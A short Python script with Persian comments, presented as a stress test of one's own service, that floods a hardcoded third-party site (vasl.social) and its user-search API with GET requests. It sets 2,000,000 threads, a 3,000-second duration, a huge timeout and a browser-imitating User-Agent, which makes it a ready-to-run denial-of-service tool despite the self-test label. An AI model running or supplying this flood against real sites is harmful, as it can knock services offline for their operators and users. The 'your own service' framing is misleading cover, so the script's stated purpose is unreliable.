#!/usr/bin/env python3
# stress_test.py — تست فشار روی سرویس خودت
# نصب: pip install requests
import requests, threading, time, sys

# ---------- تنظیمات ----------
TARGET = "https://vasl.social"      # آدرس هدف
PATHS  = ["/", "/api/v1/users/search?q=test"]  # مسیرهایی که تحت فشار قرار میگیرن
THREADS = 2000000   # تعداد نخ — برای شروع کم نگه دار، کم‌کم ببر بالا
DURATION = 3000      # مدت تست به ثانیه
TIMEOUT = 100000
# ----------------------------

stop_time = time.time() + DURATION
counter = {"ok":0, "err":0, "codes":{}}
lock = threading.Lock()

def worker():
    sess = requests.Session()
    while time.time() < stop_time:
        path = PATHS[counter["ok"] % len(PATHS)]  # چرخشی بین مسیرها
        try:
            r = sess.get(TARGET + path, timeout=TIMEOUT,
                         headers={"User-Agent": "Mozilla/5.0"})
            with lock:
                counter["ok"] += 1
                counter["codes"][r.status_code] = counter["codes"].get(r.status_code, 0) + 1
        except Exception:
            with lock:
                counter["err"] += 1

threads = [threading.Thread(target=worker, daemon=True) for _ in range(THREADS)]
start = time.time()
for t in threads: t.start()
for t in threads: t.join()

elapsed = time.time() - start
print(f"\nمدت: {elapsed:.1f}s | موفق: {counter['ok']} | خطا: {counter['err']}")
print(f"RPS: {counter['ok']/elapsed:.1f}")
print("کدها:", counter["codes"])
